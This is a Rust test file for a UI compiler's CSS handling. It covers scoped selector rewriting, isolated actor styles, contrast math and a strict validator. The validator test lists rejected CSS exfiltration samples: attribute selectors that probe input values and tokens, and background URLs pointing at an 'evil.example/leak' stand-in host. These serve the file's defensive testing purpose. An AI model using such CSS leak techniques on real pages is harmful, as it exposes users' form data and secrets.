use wodget::{
    check::{CheckOptions, Policy, check_profile_with_options},
    compile, css, parser,
    wasm::{WasmEmitOptions, compile_wasm},
    web::{self, profile::Profile},
};

fn empty_policy(actors: &[&str]) -> Policy {
    let mut map = serde_json::Map::new();
    for &a in actors {
        map.insert(a.into(), serde_json::json!({"reads": [], "uses": []}));
    }
    Policy::from_value(serde_json::json!({
        "schema_version": 3,
        "data": {},
        "capabilities": {},
        "actors": map
    }))
    .expect("valid policy")
}

#[test]
fn scoped_style_in_component_and_actor_emits_deterministic_token_and_rewrites_selectors() {
    let source = r#"
app "Scoped CSS Demo" {
  layout workspace;
  tokens {
    --space-3: 12px;
    light {
      --bg: #ffffff;
      --surface: #f4f6f4;
      --text: #1a1f1a;
      --border: #4a554a;
      --accent: rgb(15, 95, 84);
    }
    dark {
      --bg: #111614;
      --surface: #1b221f;
      --text: #eef3ef;
      --border: #8fa094;
      --accent: rgb(102, 222, 204);
    }
  }
  style {
    .global-banner { background: var(--surface); color: var(--text); }
  }
  component StatusCard {
    prop title: text;
    slot body;
    scoped style {
      @keyframes pulse {
        from { opacity: 0.8; }
        to { opacity: 1; }
      }
      .card {
        padding: var(--space-3);
        border: 1px solid var(--border);
        border-radius: 6px;
        container-type: inline-size;
        animation: pulse 200ms linear;
      }
      .card > .title:hover { color: var(--accent); }
      .title::after { content: "!"; }
      @media (min-width: 600px) {
        @container (min-width: 300px) {
          .card { padding-inline: 20px; margin-block: 8px; inset-inline: 0; }
        }
      }
    }
    view {
      <article class="card">
        <h3 class="title">{title}</h3>
        <div class="slot-host"><slot name="body"></slot></div>
      </article>
    }
  }
  actor main {
    scoped style {
      .wrap { padding-block: 16px; }
      .slot-child { color: var(--text); }
    }
    view {
      <main class="wrap">
        <div class="global-banner">Banner</div>
        <StatusCard title="Active">
          <fill name="body"><span class="slot-child">Caller content</span></fill>
        </StatusCard>
      </main>
    }
  }
}
"#;
    let policy = empty_policy(&["main"]);
    let program = parser::parse(source).expect("parse scoped style app");
    let checked = check_profile_with_options(
        &program,
        &policy,
        Profile::Uix1,
        CheckOptions {
            strict_css: true,
            require_wcag_aa: false,
        },
    )
    .expect("check with --strict-css");

    let comp_tok = css::scoped::scope_token("component", "StatusCard");
    let actor_tok = css::scoped::scope_token("actor", "main");
    assert!(wodget_dom_vocab::is_safe_scope_token_value(&comp_tok));
    assert!(wodget_dom_vocab::is_safe_scope_token_value(&actor_tok));
    assert_ne!(comp_tok, actor_tok);

    // Classic web emission + WASM emission produce identical CSS!
    let web_artifacts = web::emit(&checked);
    let wasm_bundle = compile_wasm(
        source,
        &policy,
        Profile::Uix1,
        &WasmEmitOptions {
            strict_css: true,
            ..WasmEmitOptions::default()
        },
    )
    .expect("compile wasm with --strict-css");

    assert_eq!(web_artifacts.files["app.css"], wasm_bundle.app_css);
    let emitted_css = &web_artifacts.files["app.css"];

    // Tokens emitted to :root + @media (prefers-color-scheme: dark).
    assert!(emitted_css.contains(":root{--space-3:12px;--bg:#ffffff;"));
    assert!(emitted_css.contains("@media (prefers-color-scheme: dark){:root{--bg:#111614;"));

    // Global style stays unscoped.
    assert!(emitted_css.contains(".global-banner{background:var(--surface);color:var(--text);}"));

    // Scoped selectors rewritten cleanly preserving combinators, pseudos, @media, @container, @keyframes.
    let comp_attr = format!("[data-w-s=\"{comp_tok}\"]");
    let actor_attr = format!("[data-w-s=\"{actor_tok}\"]");
    assert!(emitted_css.contains(&format!(".card{comp_attr}{{")));
    assert!(emitted_css.contains(&format!(
        ".card{comp_attr} > .title{comp_attr}:hover{{color:var(--accent);}}"
    )));
    assert!(emitted_css.contains(&format!(".title{comp_attr}::after{{content:\"!\";}}")));
    assert!(emitted_css.contains(&format!(
        "@media (min-width: 600px){{@container (min-width: 300px){{.card{comp_attr}{{padding-inline:20px;margin-block:8px;inset-inline:0;}}"
    )));
    assert!(emitted_css.contains(&format!("@keyframes ifc-animation-{comp_tok}-pulse{{")));
    assert!(emitted_css.contains(&format!(
        "animation:ifc-animation-{comp_tok}-pulse 200ms linear;"
    )));
    assert!(emitted_css.contains(&format!(".wrap{actor_attr}{{padding-block:16px;}}")));

    // IR stamps `data-w-s` on component elements and caller slot fills keep actor's `data-w-s`.
    let ir_json = &web_artifacts.files["ir.json"];
    assert!(ir_json.contains(&format!("\"data-w-s\": \"{comp_tok}\"")));
    assert!(ir_json.contains(&format!("\"data-w-s\": \"{actor_tok}\"")));
}

#[test]
fn isolated_style_actor_wraps_slots_with_contain_and_scopes_rules_to_slot() {
    let source = r#"
app "Isolated Actors" {
  layout workspace {
    <main class="shell">
      <actor-slot name="left_pane" />
      <actor-slot name="right_pane" />
    </main>
  }
  actor left isolated_style {
    style {
      .badge { color: #ffffff; background: #103060; padding: 6px; }
    }
    view in left_pane {
      <section><span class="badge">Left</span></section>
    }
  }
  actor right {
    isolated_style;
    scoped style {
      .badge { color: #ffffff; background: #701020; padding: 6px; }
    }
    view in right_pane {
      <section><span class="badge">Right</span></section>
    }
  }
}
"#;
    let policy = empty_policy(&["left", "right"]);
    let out = compile(source, &policy).expect("compile isolated actors");
    let css = &out.files["app.css"];

    assert!(css.contains("[data-wodget-slot=\"left_pane\"]{contain:layout style paint;}"));
    assert!(css.contains("[data-wodget-slot=\"right_pane\"]{contain:layout style paint;}"));
    assert!(css.contains(
        "[data-wodget-slot=\"left_pane\"] .badge{color:#ffffff;background:#103060;padding:6px;}"
    ));
    let right_tok = css::scoped::scope_token("actor", "right");
    assert!(css.contains(&format!(
        "[data-wodget-slot=\"right_pane\"] .badge[data-w-s=\"{right_tok}\"]{{color:#ffffff;background:#701020;padding:6px;}}"
    )));
}

#[test]
fn strict_css_rejects_exfiltration_urls_and_unconfined_fixed_or_z_index() {
    let policy = empty_policy(&["main"]);

    // 1. Attribute exfiltration selectors rejected both via raw strict checker and parse/check.
    for bad_css in [
        r#"input[value^="a"] { color: red; }"#,
        r#"[data-secret*="x"] { color: red; }"#,
        r#"[data-token$="9"] { color: red; }"#,
        r#"[data-tags~="admin"] { color: red; }"#,
        r#"input[value="secret"] { color: red; }"#,
        r#".x { background: url(https://evil.example/leak?a=1); }"#,
        r#".x { background: url("//evil.example/leak.png"); }"#,
    ] {
        assert!(
            css::strict::validate_raw_css(bad_css, &["./assets/logo.png"]).is_err(),
            "strict raw check must reject: {bad_css}"
        );
    }
    // Bundled local asset URL is admitted by strict raw check.
    assert!(
        css::strict::validate_raw_css(
            r#".logo { background: url("./assets/logo.png"); }"#,
            &["./assets/logo.png"]
        )
        .is_ok()
    );

    // 2. position: fixed and arbitrary z-index rejected on ordinary rules under --strict-css,
    //    but admitted without --strict-css (backwards-compatible) AND admitted on dialog/overlay slots!
    let bad_fixed = r#"
app "StrictFixed" {
  layout workspace;
  style {
    .spoof { position: fixed; top: 0; left: 0; }
  }
  actor main { view { <div class="spoof">Spoof</div> } }
}
"#;
    let parsed_fixed = parser::parse(bad_fixed).unwrap();
    // Backwards-compatible without --strict-css
    assert!(
        check_profile_with_options(
            &parsed_fixed,
            &policy,
            Profile::Uix1,
            CheckOptions::default()
        )
        .is_ok()
    );
    // Rejected under --strict-css
    let err = check_profile_with_options(
        &parsed_fixed,
        &policy,
        Profile::Uix1,
        CheckOptions {
            strict_css: true,
            require_wcag_aa: false,
        },
    )
    .err()
    .expect("must reject position: fixed outside overlay");
    assert_eq!(err.code, "STRICT_CSS_POSITION_FIXED");

    let bad_z = r#"
app "StrictZ" {
  layout workspace;
  style {
    .spoof { position: relative; z-index: 9999; }
  }
  actor main { view { <div class="spoof">Spoof</div> } }
}
"#;
    let parsed_z = parser::parse(bad_z).unwrap();
    let err = check_profile_with_options(
        &parsed_z,
        &policy,
        Profile::Uix1,
        CheckOptions {
            strict_css: true,
            require_wcag_aa: false,
        },
    )
    .err()
    .expect("must reject arbitrary z-index");
    assert_eq!(err.code, "STRICT_CSS_Z_INDEX");

    // 3. Declared dialog/overlay slot and safe transitions/@keyframes/@container/logical properties admitted!
    let good_strict = r#"
app "StrictGood" {
  layout workspace {
    <main>
      <actor-slot name="content" />
      <actor-slot name="dialog_overlay" />
    </main>
  }
  style {
    @keyframes fade { from { opacity: 0; } to { opacity: 1; } }
    .card {
      margin-inline: 12px;
      padding-block: 16px;
      inset-inline: 0;
      inline-size: 100%;
      container-type: inline-size;
      transition: opacity 150ms ease;
      animation: fade 150ms ease;
    }
    @container (inline-size >= 320px) {
      .card { padding-inline: 24px; }
    }
    dialog.ui-dialog { position: fixed; z-index: 50; }
  }
  actor main {
    view in content { <div class="card">Safe</div> }
  }
  actor modal isolated_style {
    style {
      .panel { position: fixed; z-index: 100; }
    }
    view in dialog_overlay { <div class="panel">Overlay</div> }
  }
}
"#;
    let policy2 = empty_policy(&["main", "modal"]);
    let parsed_good = parser::parse(good_strict).unwrap();
    assert!(
        check_profile_with_options(
            &parsed_good,
            &policy2,
            Profile::Uix1,
            CheckOptions {
                strict_css: true,
                require_wcag_aa: false,
            },
        )
        .is_ok()
    );
}

#[test]
fn wcag_relative_luminance_and_contrast_math_matches_spec() {
    let white = css::tokens::parse_static_color("#fff").unwrap();
    let black = css::tokens::parse_static_color("rgb(0, 0, 0)").unwrap();
    let ratio = css::tokens::contrast_ratio(white, black);
    assert!((ratio - 21.0).abs() < 0.01, "white vs black = {ratio}");

    let mid = css::tokens::parse_static_color("#767676").unwrap();
    let r_mid = css::tokens::contrast_ratio(mid, white);
    assert!((4.5..4.6).contains(&r_mid), "#767676 on #fff = {r_mid}");
}
